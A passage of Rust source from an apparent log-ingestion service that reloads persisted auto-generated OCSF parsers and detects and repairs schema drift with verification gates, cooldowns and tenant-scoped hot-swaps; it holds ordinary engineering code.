            let is_disabled = has_disabled_marker || meta.as_ref().is_some_and(|m| m.disabled);

            let canonical_name = meta
                .as_ref()
                .map(|m| m.parser_name.clone())
                .unwrap_or_else(|| parsed_yaml.name.clone());
            let source_type = meta
                .as_ref()
                .map(|m| m.source_type.clone())
                .or_else(|| parsed_yaml.match_values.first().cloned())
                .unwrap_or_else(|| {
                    canonical_name
                        .strip_suffix("_ocsf")
                        .unwrap_or(&canonical_name)
                        .to_string()
                });
            let tenant_id = hinted_tenant;
            let revision = meta.as_ref().map(|m| m.revision).unwrap_or(1);
            let updated_at_ms = meta.as_ref().map(|m| m.updated_at_ms).unwrap_or(0);
            let dedup_key = (tenant_id.clone(), canonical_name.to_ascii_lowercase());
            let candidate = ParsedPersistedCandidate {
                is_canonical: is_canonical_dir,
                yaml_text,
                parsed_yaml,
                meta,
                yaml_path,
                is_disabled,
                canonical_name,
                source_type,
                tenant_id,
                revision,
                updated_at_ms,
            };

            // Canonical `<dir>/<safe_tenant>/<parser>` writes ALWAYS override pre-upgrade legacy
            // flat or mixed-case hashed (`acme_<8hex>`) copies on restart so stale legacy YAML
            // never shadows a newer canonical promotion, rollback, or `.disabled` marker.
            match deduped.get(&dedup_key) {
                Some(existing) => {
                    let should_replace = (candidate.is_canonical && !existing.is_canonical)
                        || (candidate.is_canonical == existing.is_canonical
                            && (candidate.revision, candidate.updated_at_ms)
                                > (existing.revision, existing.updated_at_ms));
                    if should_replace {
                        deduped.insert(dedup_key, candidate);
                    }
                }
                None => {
                    deduped.insert(dedup_key, candidate);
                }
            }
        }

        // Never let a legacy copy resurrect a parser whose canonical copy failed to read/parse.
        deduped.retain(|key, cand| cand.is_canonical || !failed_canonical_keys.contains(key));

        let total_found = deduped.len() + failures.len();
        let mut loaded_parsers = Vec::new();
        let mut disabled_skipped = 0usize;

        for ParsedPersistedCandidate {
            yaml_text,
            parsed_yaml,
            meta,
            yaml_path,
            is_disabled,
            canonical_name,
            source_type,
            tenant_id,
            ..
        } in deduped.into_values()
        {

            let parsed_forged = parse_parser_yaml(&yaml_text).ok();
            let embedded_raws: Vec<String> = parsed_forged
                .as_ref()
                .map(|p| p.golden_samples.iter().map(|g| g.raw.clone()).collect())
                .unwrap_or_default();
            let yaml_default_source_type = parsed_forged
                .as_ref()
                .and_then(|p| p.source_type.clone())
                .or_else(|| parsed_yaml.match_values.first().cloned())
                .unwrap_or_else(|| {
                    canonical_name
                        .strip_suffix("_ocsf")
                        .unwrap_or(&canonical_name)
                        .to_string()
                });
            let yaml_embedded_fingerprints: Vec<String> = embedded_raws
                .iter()
                .map(|s| s.trim())
                .filter(|s| !s.is_empty())
                .map(structural_fingerprint)
                .collect::<BTreeSet<_>>()
                .into_iter()
                .collect();
            let yaml_sha256 = crate::ingest::enrich::sha256_hex(yaml_text.as_bytes());

            let mut fp_set: BTreeSet<String> = meta
                .as_ref()
                .map(|m| m.fingerprints.iter())
                .into_iter()
                .flatten()
                .map(|s| s.trim())
                .filter(|s| !s.is_empty())
                .map(ToOwned::to_owned)
                .collect();
            for fp in &yaml_embedded_fingerprints {
                fp_set.insert(fp.clone());
            }
            let fingerprints: Vec<String> = fp_set.into_iter().take(64).collect();

            if is_disabled {
                // Respect disabled markers across restarts: never reactivate into ParserRegistry,
                // while retaining tracked metadata so status endpoints & re-enable calls see it.
                let tracked_key = (tenant_id.clone(), canonical_name.to_ascii_lowercase());
                let persisted_ir = meta
                    .as_ref()
                    .and_then(|m| m.ir.clone())
                    .or_else(|| parsed_forged.and_then(|p| p.ir));
                let record = AutoForgedParserRecord {
                    parser_name: canonical_name,
                    source_type,
                    ocsf_version: parsed_yaml.ocsf_version,
                    tenant_id,
                    fingerprints,
                    backend_used: meta
                        .as_ref()
                        .map(|m| m.backend_used.clone())
                        .unwrap_or_else(|| "persisted".to_string()),
                    revision: meta.as_ref().map(|m| m.revision).unwrap_or(1),
                    updated_at_ms: meta
                        .as_ref()
                        .map(|m| m.updated_at_ms)
                        .unwrap_or_else(|| chrono::Utc::now().timestamp_millis()),
                    parser_yaml: yaml_text,
                    yaml_sha256: yaml_sha256.clone(),
                    ir: persisted_ir,
                    persisted_path: Some(yaml_path),
                    disabled: true,
                    last_drift_blocked_reason: None,
                    last_drift_blocked_at_ms: None,
                    last_drift_regression_errors: Vec::new(),
                };
                self.tracked
                    .write()
                    .expect("forge tracked lock poisoned")
                    .insert(tracked_key.clone(), record);
                self.set_promote_cache(
                    tracked_key,
                    Some(TrackedPromoteCache {
                        yaml_sha256,
                        yaml_default_source_type,
                        yaml_embedded_fingerprints,
                        last_samples_sha256: None,
                    }),
                );
                disabled_skipped += 1;
                continue;
            }

            // The samples run below only without recorded baseline keys. This keeps boot from
            // starting one worker process per installed parser (NAN-6314).
            let needs_baseline = !embedded_raws.is_empty()
                && meta.as_ref().is_none_or(|m| m.baseline_unmapped_keys.is_empty());
            if let Some(ir) = needs_baseline
                .then(|| {
                    meta.as_ref()
                        .and_then(|m| m.ir.as_ref())
                        .or_else(|| parsed_forged.as_ref().and_then(|p| p.ir.as_ref()))
                })
                .flatten()
            {
                ocsf_forge::verifier::recognize_installed(ir, self.engine.active_contract());
            }
            let compiled = match compile_vrl_safe(&parsed_yaml.parser_vrl) {
                Ok(c) => c,
                Err(e) => {
                    failures.push(CompileFailure {
                        path: yaml_path.display().to_string(),
                        name: parsed_yaml.name,
                        error: e,
                    });
                    continue;
                }
            };

            let baseline_keys: HashSet<String> = match meta
                .as_ref()
                .filter(|m| !m.baseline_unmapped_keys.is_empty())
            {
                Some(m) => m.baseline_unmapped_keys.iter().cloned().collect(),
                None if !embedded_raws.is_empty() => {
                    collect_baseline_unmapped_keys(&compiled, &embedded_raws)
                }
                None => HashSet::new(),
            };
            let baseline_opt =
                if baseline_keys.is_empty() && embedded_raws.is_empty() && meta.is_none() {
                    None
                } else {
                    Some(baseline_keys)
                };

            let mut match_values = parsed_yaml.match_values.clone();
            if !match_values.iter().any(|m| m == &source_type) {
                match_values.push(source_type.clone());
            }
            let is_builtin_override = meta.as_ref().is_some_and(|m| m.is_builtin_override);
            if is_builtin_override {
                if let Some(builtin_info) = registry
                    .get_global_parser_info(&canonical_name)
                    .filter(|info| !info.auto_forged && info.tenant_scope.is_none())
                {
                    for alias in &builtin_info.match_values {
                        if !match_values.iter().any(|m| m.eq_ignore_ascii_case(alias)) {
                            match_values.push(alias.clone());
                        }
                    }
                }
            }

            let primary_fp = fingerprints.first().map(String::as_str);
            let lowered_program = compile_vrl_program_with_safe_fallback(&parsed_yaml.parser_vrl, compiled);
            if let Err(collision) = lowered_program.and_then(|program| registry.try_hot_swap_compiled_vrl_program_with_metadata(
                &canonical_name,
                program,
                parsed_yaml.parser_vrl.len(),
                Some(parsed_yaml.parser_vrl.as_bytes()),
                &parsed_yaml.ocsf_version,
                &match_values,
                primary_fp,
                HotSwapParserMetadata {
                    tenant_scope: Some(tenant_id.clone()),
                    category: parsed_yaml.category.or_else(|| Some("auto_forged".to_string())),
                    vendor: parsed_yaml.vendor,
                    product: parsed_yaml.product,
                    auto_forged: true,
                    is_pipeline: false,
                    baseline_unmapped_keys: baseline_opt,
                    baseline_warmup_events: None,
                    allow_tenant_builtin_override: is_builtin_override,
                    ocsf_auto_normalize: parsed_yaml.ocsf_auto_normalize,
                },
            )) {
                failures.push(CompileFailure {
                    path: yaml_path.display().to_string(),
                    name: canonical_name,
                    error: collision,
                });
                continue;
            }

            // Restore any additional fingerprints (e.g. from prior drift repairs) strictly for `tenant_id`.
            for extra_fp in fingerprints.iter().skip(1) {
                let _ =
                    registry.bind_fingerprint_for_tenant(&tenant_id, extra_fp, &canonical_name);
            }

            let tracked_key = (tenant_id.clone(), canonical_name.to_ascii_lowercase());
            let persisted_ir = meta
                .as_ref()
                .and_then(|m| m.ir.clone())
                .or_else(|| parsed_forged.and_then(|p| p.ir));
            let record = AutoForgedParserRecord {
                parser_name: canonical_name.clone(),
                source_type,
                ocsf_version: parsed_yaml.ocsf_version,
                tenant_id,
                fingerprints,
                backend_used: meta
                    .as_ref()
                    .map(|m| m.backend_used.clone())
                    .unwrap_or_else(|| "persisted".to_string()),
                revision: meta.as_ref().map(|m| m.revision).unwrap_or(1),
                updated_at_ms: meta
                    .as_ref()
                    .map(|m| m.updated_at_ms)
                    .unwrap_or_else(|| chrono::Utc::now().timestamp_millis()),
                parser_yaml: yaml_text,
                yaml_sha256: yaml_sha256.clone(),
                ir: persisted_ir,
                persisted_path: Some(yaml_path),
                disabled: false,
                last_drift_blocked_reason: None,
                last_drift_blocked_at_ms: None,
                last_drift_regression_errors: Vec::new(),
            };
            self.tracked
                .write()
                .expect("forge tracked lock poisoned")
                .insert(tracked_key.clone(), record);
            self.set_promote_cache(
                tracked_key,
                Some(TrackedPromoteCache {
                    yaml_sha256,
                    yaml_default_source_type,
                    yaml_embedded_fingerprints,
                    last_samples_sha256: None,
                }),
            );
            loaded_parsers.push(canonical_name);
        }

        Ok(AutoParsersLoadReport {
            dir: dir_str,
            total_found,
            loaded_ok: loaded_parsers.len(),
            disabled_skipped,
            loaded_parsers,
            failures,
        })
    }

    /// Select clean drift samples appropriate for the fired [`DriftTriggerReason`] without
    /// cross-contaminating parse fallbacks and novel-unmapped-key spikes.
    pub fn drift_samples_for_trigger(
        snapshot: &ParserDriftSnapshot,
        trigger: &DriftTriggerReason,
    ) -> Vec<String> {
        match trigger {
            DriftTriggerReason::BaseEventFallbackSpike { .. } => {
                if !snapshot.fallback_samples.is_empty() {
                    snapshot.fallback_samples.clone()
                } else {
                    snapshot.unmapped_key_spike_samples.clone()
                }
            }
            DriftTriggerReason::UnmappedKeySpike { .. } => {
                snapshot.unmapped_key_spike_samples.clone()
            }
            DriftTriggerReason::Combined { .. } => {
                let mut seen = BTreeSet::new();
                let mut out = Vec::new();
                for s in snapshot
                    .fallback_samples
                    .iter()
                    .chain(snapshot.unmapped_key_spike_samples.iter())
                {
                    if seen.insert(s.clone()) {
                        out.push(s.clone());
                    }
                }
                out
            }
            DriftTriggerReason::None => Vec::new(),
        }
    }

    /// Evaluate whether a live [`ParserDriftSnapshot`] exceeds this bridge's [`DriftPolicy`]
    /// using sliding 1h/24h window counters (so drift triggers promptly even after 100M historical
    /// healthy events, and decays cleanly when idle).
    pub fn evaluate_drift(&self, snapshot: &ParserDriftSnapshot) -> DriftTriggerReason {
        let (win_total, win_fallbacks, win_spikes) =
            if snapshot.window_1h_events > 0 || snapshot.window_24h_events > 0 {
                if snapshot.window_1h_events >= self.drift_policy.min_events {
                    (
                        snapshot.window_1h_events,
                        snapshot.window_1h_fallbacks,
                        snapshot.window_1h_spikes,
                    )
                } else {
                    (
                        snapshot.window_24h_events,
                        snapshot.window_24h_fallbacks,
                        snapshot.window_24h_spikes,
                    )
                }
            } else if snapshot.last_observed_ms.is_some() {
                // Idle parser whose sliding windows decayed past 24h: do NOT fall back to stale
                // lifetime counters.
                return DriftTriggerReason::None;
            } else {
                (
                    snapshot.total_events,
                    snapshot.base_event_fallbacks,
                    snapshot.unmapped_key_spike_events,
                )
            };

        if win_total < self.drift_policy.min_events {
            return DriftTriggerReason::None;
        }

        let fallback_sample_count = if !snapshot.fallback_samples.is_empty() {
            snapshot.fallback_samples.len()
        } else {
            snapshot.unmapped_key_spike_samples.len()
        };
        let unmapped_sample_count = snapshot.unmapped_key_spike_samples.len();

        let denom = win_total.max(1) as f64;
        let fallback_ratio = win_fallbacks as f64 / denom;
        let unmapped_spike_ratio = win_spikes as f64 / denom;

        let fallback_hit = fallback_ratio > self.drift_policy.max_fallback_ratio
            && fallback_sample_count >= self.drift_policy.min_drift_samples;
        let unmapped_hit = unmapped_spike_ratio > self.drift_policy.max_unmapped_spike_ratio
            && snapshot.novel_unmapped_keys.len() >= self.drift_policy.min_novel_unmapped_keys
            && unmapped_sample_count >= self.drift_policy.min_drift_samples;

        match (fallback_hit, unmapped_hit) {
            (true, true) => DriftTriggerReason::Combined {
                fallback_ratio,
                unmapped_spike_ratio,
                novel_keys: snapshot.novel_unmapped_keys.clone(),
            },
            (true, false) => DriftTriggerReason::BaseEventFallbackSpike {
                fallback_ratio,
                threshold: self.drift_policy.max_fallback_ratio,
                fallbacks: win_fallbacks,
                total_events: win_total,
            },
            (false, true) => DriftTriggerReason::UnmappedKeySpike {
                unmapped_spike_ratio,
                threshold: self.drift_policy.max_unmapped_spike_ratio,
                spike_events: win_spikes,
                total_events: win_total,
                novel_keys: snapshot.novel_unmapped_keys.clone(),
            },
            (false, false) => DriftTriggerReason::None,
        }
    }

    /// Inspect live rolling drift telemetry for `parser_name` and, if schema drift crossed
    /// threshold (and is not in blocked-repair cooldown), run `ForgeEngine::repair_on_drift_with_prior_ir`
    /// with the hard 100% golden-sample + <=10% field-coverage regression gates. Promotes v2 ONLY
    /// when `repair.promotion_allowed && repair.artifact.verification.passed`; otherwise keeps v1
    /// live and returns structured drift-blocked diagnostics!
    pub async fn check_and_repair_drift(
        &self,
        registry: &ParserRegistry,
        parser_name: &str,
        auto_parsers_dir: Option<&Path>,
    ) -> Result<DriftCheckOutcome> {
        self.check_and_repair_drift_for_tenant(registry, None, parser_name, auto_parsers_dir)
            .await
    }

    /// Tenant-scoped variant of [`Self::check_and_repair_drift`].
    pub async fn check_and_repair_drift_for_tenant(
        &self,
        registry: &ParserRegistry,
        tenant_id_hint: Option<&str>,
        parser_name: &str,
        auto_parsers_dir: Option<&Path>,
    ) -> Result<DriftCheckOutcome> {
        let telemetry = match tenant_id_hint.map(str::trim).filter(|s| !s.is_empty()) {
            Some(tid) => registry.drift_snapshot_for_tenant(tid, parser_name),
            None => registry.drift_snapshot(parser_name),
        }
        .ok_or_else(|| anyhow!("parser `{parser_name}` is not loaded in registry"))?;
        let canonical = telemetry.parser_name.clone();
        let trigger = self.evaluate_drift(&telemetry);

        if !trigger.is_triggered() {
            return Ok(DriftCheckOutcome {
                parser_name: canonical,
                drift_detected: false,
                trigger_reason: trigger,
                telemetry: Some(telemetry),
                repair_attempted: false,
                promotion_allowed: false,
                promoted_v2: false,
                v1_kept_live: true,
                generation: None,
                hotswap_us: 0,
                persisted_path: None,
                blocked_reason: None,
                golden_total: 0,
                golden_passed: 0,
                regression_errors: Vec::new(),
                v1_field_retention_ratio: 1.0,
                dropped_v1_fields: Vec::new(),
                backend_used: None,
                verification: None,
                repaired_yaml: None,
                token_usage: None,
            });
        }

        let effective_tenant_hint = tenant_id_hint
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .or(telemetry.tenant_scope.as_deref());
        let resolved = self.resolve_existing_parser_source(
            effective_tenant_hint,
            &canonical,
            auto_parsers_dir,
        )?;
        let existing_yaml = resolved.parser_yaml;
        let tenant_id = resolved.tenant_id;
        let existing_fps = resolved.fingerprints;

        // P2-3: Enforce blocked-repair cooldown so a repeatedly failing drift repair cannot
        // spin-loop LLM synthesis calls on every health check.
        if let Some(remaining_secs) = self.blocked_repair_cooldown_remaining_secs(&tenant_id, &canonical)
        {
            let tracked = self.get_tracked_record_for_tenant(&tenant_id, &canonical);
            let reason = format!(
                "drift repair in cooldown ({remaining_secs}s remaining after prior blocked repair)"
            );
            return Ok(DriftCheckOutcome {
                parser_name: canonical,
                drift_detected: true,
                trigger_reason: trigger,
                telemetry: Some(telemetry),
                repair_attempted: false,
                promotion_allowed: false,
                promoted_v2: false,
                v1_kept_live: true,
                generation: None,
                hotswap_us: 0,
                persisted_path: None,
                blocked_reason: Some(reason),
                golden_total: 0,
                golden_passed: 0,
                regression_errors: tracked
                    .map(|r| r.last_drift_regression_errors)
                    .unwrap_or_default(),
                v1_field_retention_ratio: 1.0,
                dropped_v1_fields: Vec::new(),
                backend_used: None,
                verification: None,
                repaired_yaml: None,
                token_usage: None,
            });
        }

        // B6: Enforce per-parser promotion cooldown / flap breaker so noisy feeds cannot
        // trigger repeated promotions within `min_promote_interval_secs`.
        if let Some(remaining_secs) = self.promotion_cooldown_remaining_secs(&tenant_id, &canonical) {
            let reason = format!(
                "drift repair promotion in flap-breaker cooldown ({remaining_secs}s remaining after prior promotion)"
            );
            return Ok(DriftCheckOutcome {
                parser_name: canonical,
                drift_detected: true,
                trigger_reason: trigger,
                telemetry: Some(telemetry),
                repair_attempted: false,
                promotion_allowed: false,
                promoted_v2: false,
                v1_kept_live: true,
                generation: None,
                hotswap_us: 0,
                persisted_path: None,
                blocked_reason: Some(reason),
                golden_total: 0,
                golden_passed: 0,
                regression_errors: Vec::new(),
                v1_field_retention_ratio: 1.0,
                dropped_v1_fields: Vec::new(),
                backend_used: None,
                verification: None,
                repaired_yaml: None,
                token_usage: None,
            });
        }

        let drifted_samples = Self::drift_samples_for_trigger(&telemetry, &trigger);

        let mut outcome = self
            .repair_and_maybe_promote(
                registry,
                &existing_yaml,
                &drifted_samples,
                &tenant_id,
                &existing_fps,
                Some(&canonical),
                auto_parsers_dir,
                true,
            )
            .await?;
        outcome.drift_detected = true;
        outcome.trigger_reason = trigger;
        outcome.telemetry = Some(telemetry);
        Ok(outcome)
    }

    /// Run `ForgeEngine::repair_on_drift` against an explicit `existing_yaml` + `drifted_samples`,
    /// optionally promoting v2 via atomic `ArcSwap` + disk persistence ONLY when the hard
    /// golden-sample regression gate AND all 5 verification gates pass.
    #[allow(clippy::too_many_arguments)]
    pub async fn repair_and_maybe_promote(
        &self,
        registry: &ParserRegistry,
        existing_yaml: &str,
        drifted_samples: &[String],
        tenant_id: &str,
        existing_fingerprints: &[String],
        target_parser_name: Option<&str>,
        auto_parsers_dir: Option<&Path>,
        promote: bool,
    ) -> Result<DriftCheckOutcome> {
        self.repair_and_maybe_promote_with_engine(
            None,
            registry,
            existing_yaml,
            drifted_samples,
            tenant_id,
            existing_fingerprints,
            target_parser_name,
            auto_parsers_dir,
            promote,
        )
        .await
    }

    /// Variant of [`Self::repair_and_maybe_promote`] allowing an explicit per-request
    /// [`ForgeEngine`] override while updating this bridge's tracked auto-parser state in place.
    ///
    /// Always enforces `allow_global_builtin_override = false` (tenant-scoped overrides only).
    #[allow(clippy::too_many_arguments)]
    pub async fn repair_and_maybe_promote_with_engine(
        &self,
        engine_override: Option<&ForgeEngine>,
        registry: &ParserRegistry,
        existing_yaml: &str,
        drifted_samples: &[String],
        tenant_id: &str,
        existing_fingerprints: &[String],
        target_parser_name: Option<&str>,
        auto_parsers_dir: Option<&Path>,
        promote: bool,
    ) -> Result<DriftCheckOutcome> {
        self.repair_and_maybe_promote_with_options(
            engine_override,
            registry,
            existing_yaml,
            drifted_samples,
            Some(tenant_id),
            existing_fingerprints,
            target_parser_name,
            auto_parsers_dir,
            promote,
            false,
        )
        .await
    }

    /// Full-control schema-drift repair & optional promotion entry point enforcing `NEW-P0-1`:
    ///
    /// - NEVER hot-swaps a built-in parser into global `by_name`/`by_match` (`tenant_scope: None`,
    ///   `auto_forged: false`) unless BOTH `allow_global_builtin_override == true` AND `tenant_id`
    ///   is `None`/empty (platform-global scope).
    /// - For any tenant-scoped repair of a built-in parser (or whenever
    ///   `allow_global_builtin_override == false`), persists to
    ///   `<auto_parsers_dir>/<effective_tenant>/<parser_name>/parser.yaml` with
    ///   `is_builtin_override: true` and hot-swaps into `by_tenant_name`/`by_tenant_match` ONLY
    ///   for that tenant (leaving all other tenants on the untouched global built-in!).
    #[allow(clippy::too_many_arguments)]
    pub async fn repair_and_maybe_promote_with_options(
        &self,
        engine_override: Option<&ForgeEngine>,
        registry: &ParserRegistry,
        existing_yaml: &str,
        drifted_samples: &[String],
        tenant_id: Option<&str>,
        existing_fingerprints: &[String],
        target_parser_name: Option<&str>,
        auto_parsers_dir: Option<&Path>,
        promote: bool,
        allow_global_builtin_override: bool,
    ) -> Result<DriftCheckOutcome> {
        let non_empty_drifted: Vec<String> = drifted_samples
            .iter()
            .map(|s| s.trim())
            .filter(|s| !s.is_empty())
            .map(ToOwned::to_owned)
            .collect();
        if non_empty_drifted.is_empty() {
            bail!("at least one non-empty drifted sample is required for repair_on_drift");
        }

        let parsed_existing = parse_parser_yaml(existing_yaml)?;
        let effective_name = sanitize_parser_name(
            target_parser_name
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .unwrap_or(&parsed_existing.name),
        )?;
        let raw_tenant = tenant_id.map(str::trim).filter(|s| !s.is_empty());
        let is_global_scope = raw_tenant.is_none();
        let effective_tenant = raw_tenant
            .map(str::to_owned)
            .unwrap_or_else(|| DEFAULT_TENANT_ID.to_string());

        let prior_ir: Option<OcsfParserIr> = self
            .get_tracked_record_for_tenant(&effective_tenant, &effective_name)
            .and_then(|r| r.ir)
            .or_else(|| {
                self.resolve_existing_parser_source(
                    Some(&effective_tenant),
                    &effective_name,
                    auto_parsers_dir,
                )
                .ok()
                .and_then(|src| src.prior_ir)
            });

        let active_engine = engine_override.unwrap_or(self.engine.as_ref());
        let repair: DriftRepairResult = active_engine
            .repair_on_drift_with_prior_ir(existing_yaml, &non_empty_drifted, prior_ir.as_ref())
            .await?;

        let gate_ok = repair.promotion_allowed && repair.artifact.verification.passed;
        let blocked_reason = if !gate_ok {
            Some(format_drift_block_reason(&repair))
        } else {
            None
        };

        if !promote || !gate_ok {
            if let Some(reason) = &blocked_reason {
                self.record_drift_blocked_with_dir(
                    &effective_tenant,
                    &effective_name,
                    reason.clone(),
                    repair.regression_errors.clone(),
                    auto_parsers_dir,
                );
                tracing::warn!(
                    parser = %effective_name,
                    tenant = %effective_tenant,
                    golden_passed = repair.golden_passed,
                    golden_total = repair.golden_total,
                    v1_field_retention_ratio = repair.v1_field_retention_ratio,
                    reason = %reason,
                    "ocsf-forge drift repair blocked — keeping v1 live"
                );
            }
            return Ok(DriftCheckOutcome {
                parser_name: effective_name,
                drift_detected: true,
                trigger_reason: DriftTriggerReason::None,
                telemetry: registry
                    .drift_snapshot_for_tenant(&effective_tenant, &parsed_existing.name),
                repair_attempted: true,
                promotion_allowed: gate_ok,
                promoted_v2: false,
                v1_kept_live: true,
                generation: None,
                hotswap_us: 0,
                persisted_path: None,
                blocked_reason,
                golden_total: repair.golden_total,
                golden_passed: repair.golden_passed,
                regression_errors: repair.regression_errors,
                v1_field_retention_ratio: repair.v1_field_retention_ratio,
                dropped_v1_fields: repair.dropped_v1_fields,
                backend_used: Some(repair.artifact.backend_used),
                verification: Some(repair.artifact.verification),
                repaired_yaml: Some(repair.artifact.parser_yaml),
                token_usage: Some(repair.artifact.token_usage),
            });
        }

        // Compile repaired v2 safely before persisting or hot-swapping!
        let compiled = match compile_vrl_safe(&repair.artifact.parser_vrl) {
            Ok(c) => c,
            Err(compile_err) => {
                let reason = format!(
                    "repaired v2 VRL failed safe 0.38 compile prior to hot-swap: {compile_err}"
                );
                self.record_drift_blocked_with_dir(
                    &effective_tenant,
                    &effective_name,
                    reason.clone(),
                    repair.regression_errors.clone(),
                    auto_parsers_dir,
                );
                return Ok(DriftCheckOutcome {
                    parser_name: effective_name,
                    drift_detected: true,
                    trigger_reason: DriftTriggerReason::None,
                    telemetry: registry
                        .drift_snapshot_for_tenant(&effective_tenant, &parsed_existing.name),
                    repair_attempted: true,
                    promotion_allowed: false,
                    promoted_v2: false,
                    v1_kept_live: true,
                    generation: None,
                    hotswap_us: 0,
                    persisted_path: None,
                    blocked_reason: Some(reason),
                    golden_total: repair.golden_total,
                    golden_passed: repair.golden_passed,
                    regression_errors: repair.regression_errors,
                    v1_field_retention_ratio: repair.v1_field_retention_ratio,
                    dropped_v1_fields: repair.dropped_v1_fields,
                    backend_used: Some(repair.artifact.backend_used),
                    verification: Some(repair.artifact.verification),
                    repaired_yaml: Some(repair.artifact.parser_yaml),
                    token_usage: Some(repair.artifact.token_usage),
                });
            }
        };

        let mut match_values = vec![repair.artifact.source_type.clone()];
        if let Some(prev_src) = parsed_existing.source_type {
            if !match_values.iter().any(|m| m == &prev_src) {
                match_values.push(prev_src);
            }
        }
        if let Some(stripped) = effective_name.strip_suffix("_ocsf") {
            if !match_values.iter().any(|m| m == stripped) {
                match_values.push(stripped.to_string());
            }
        }

        // Detect authorized built-in parser drift repair (loaded global built-in whose source
        // YAML lives in `self.builtin_parsers_dir` and matches either the on-disk built-in YAML or
        // a previously tracked/persisted repair of that built-in for this tenant).
        let loaded_builtin_info = registry
            .get_global_parser_info(&effective_name)
            .filter(|info| !info.auto_forged && info.tenant_scope.is_none());
        let is_builtin_repair = loaded_builtin_info.is_some()
            && parsed_existing.name.eq_ignore_ascii_case(&effective_name)
            && self
                .resolve_builtin_parser_yaml(&effective_name)
                .is_some_and(|disk_yaml| {
                    let trimmed_existing = existing_yaml.trim();
                    disk_yaml.trim() == trimmed_existing
                        || self
                            .get_tracked_record_for_tenant(&effective_tenant, &effective_name)
                            .is_some_and(|rec| rec.parser_yaml.trim() == trimmed_existing)
                        || auto_parsers_dir
                            .and_then(|dir| {
                                let st = sanitize_tenant_dir(&effective_tenant).ok()?;
                                fs::read_to_string(
                                    dir.join(st).join(&effective_name).join(PARSER_YAML_FILENAME),
                                )
                                .ok()
                            })
                            .is_some_and(|persisted| persisted.trim() == trimmed_existing)
                });

        // NEW-P0-1: NEVER mutate global `by_name`/`by_match` unless `allow_global_builtin_override`
        // is explicitly `true` AND the caller is platform-global (`tenant_id` is `None`).
        // All tenant-scoped built-in repairs (and any repair with `allow_global_builtin_override == false`)
        // ALWAYS install & persist as a tenant-scoped override (`tenant_scope: Some(effective_tenant)`,
        // `auto_forged: true`), leaving global built-ins untouched for all other tenants!
        let do_global_builtin_swap =
            is_builtin_repair && allow_global_builtin_override && is_global_scope;
        let do_tenant_builtin_override = is_builtin_repair && !do_global_builtin_swap;

        if is_builtin_repair {
            if let Some(ref info) = loaded_builtin_info {
                for alias in &info.match_values {
                    if !match_values.iter().any(|m| m.eq_ignore_ascii_case(alias)) {
                        match_values.push(alias.clone());
                    }
                }
            }
        }

        if !is_builtin_repair {
            if let Some(collision) =
                registry.would_auto_forged_collide_with_builtin(&effective_name, &match_values)
            {
                self.record_drift_blocked(
                    &effective_tenant,
                    &effective_name,
                    collision.clone(),
                    repair.regression_errors.clone(),
                );
                return Ok(DriftCheckOutcome {
                    parser_name: effective_name,
                    drift_detected: true,
                    trigger_reason: DriftTriggerReason::None,
                    telemetry: registry
                        .drift_snapshot_for_tenant(&effective_tenant, &parsed_existing.name),
                    repair_attempted: true,
                    promotion_allowed: false,
                    promoted_v2: false,
                    v1_kept_live: true,
                    generation: None,
                    hotswap_us: 0,
                    persisted_path: None,
                    blocked_reason: Some(collision),
                    golden_total: repair.golden_total,
                    golden_passed: repair.golden_passed,
                    regression_errors: repair.regression_errors,
                    v1_field_retention_ratio: repair.v1_field_retention_ratio,
                    dropped_v1_fields: repair.dropped_v1_fields,
                    backend_used: Some(repair.artifact.backend_used),
                    verification: Some(repair.artifact.verification),
                    repaired_yaml: Some(repair.artifact.parser_yaml),
                    token_usage: Some(repair.artifact.token_usage),
                });
            }
        }

        // Build combined sample set for updated v2 unmapped baseline & fingerprint bindings.
        let mut combined_samples: Vec<String> = parsed_existing
            .golden_samples
            .iter()
            .map(|g| g.raw.clone())
            .collect();
        combined_samples.extend(non_empty_drifted.iter().cloned());
        let baseline_keys = collect_baseline_unmapped_keys(&compiled, &combined_samples);
        let mut baseline_sorted: Vec<String> = baseline_keys.iter().cloned().collect();
        baseline_sorted.sort();

        // Preserve existing fingerprints + bind any newly observed drifted fingerprints for `effective_tenant`.
        let mut fp_set: BTreeSet<String> = existing_fingerprints
            .iter()
            .map(|s| s.trim().to_string())
            .filter(|s| !s.is_empty())
            .collect();
        for s in &non_empty_drifted {
            fp_set.insert(structural_fingerprint(s));
        }
        let all_fps: Vec<String> = fp_set.into_iter().collect();

        let now_ms = chrono::Utc::now().timestamp_millis();
        let tracked_key = (effective_tenant.clone(), effective_name.to_ascii_lowercase());
        let next_revision = self
            .tracked
            .read()
            .expect("forge tracked lock poisoned")
            .get(&tracked_key)
            .map(|r| r.revision + 1)
            .unwrap_or(2);

        let safe_tenant = sanitize_tenant_dir(&effective_tenant)?;
        let mut meta = ForgePersistedMeta {
            parser_name: effective_name.clone(),
            source_type: repair.artifact.source_type.clone(),
            ocsf_version: repair.artifact.ocsf_version.clone(),
            tenant_id: effective_tenant.clone(),
            fingerprints: all_fps.clone(),
            backend_used: repair.artifact.backend_used.clone(),
            revision: next_revision,
            updated_at_ms: now_ms,
            baseline_unmapped_keys: baseline_sorted,
            ir: Some(repair.artifact.ir.clone()),
            is_builtin_override: do_tenant_builtin_override,
            disabled: false,
        };

        let primary_fp = if do_global_builtin_swap {
            None
        } else {
            all_fps.first().map(String::as_str)
        };
        let t_swap = Instant::now();
        let lowered_program = compile_vrl_program_with_safe_fallback(&repair.artifact.parser_vrl, compiled);
        let mut generation = match lowered_program.and_then(|program| registry.try_hot_swap_compiled_vrl_program_with_metadata(
            &effective_name,
            program,
            repair.artifact.parser_vrl.len(),
            Some(repair.artifact.parser_vrl.as_bytes()),
            &repair.artifact.ocsf_version,
            &match_values,
            primary_fp,
            HotSwapParserMetadata {
                tenant_scope: if do_global_builtin_swap {
                    None
                } else {
                    Some(effective_tenant.clone())
                },
                category: if do_global_builtin_swap {
                    None
                } else {
                    Some("auto_forged".to_string())
                },
                vendor: Some(repair.artifact.ir.vendor_name.clone()),
                product: Some(repair.artifact.ir.product_name.clone()),
                auto_forged: !do_global_builtin_swap,
                is_pipeline: false,
                baseline_unmapped_keys: Some(baseline_keys),
                baseline_warmup_events: None,
                allow_tenant_builtin_override: do_tenant_builtin_override,
                ocsf_auto_normalize: false,
            },
        )) {
            Ok(g) => g,
            Err(collision) => {
                self.record_drift_blocked_with_dir(
                    &effective_tenant,
                    &effective_name,
                    collision.clone(),
                    repair.regression_errors.clone(),
                    auto_parsers_dir,
                );
                return Ok(DriftCheckOutcome {
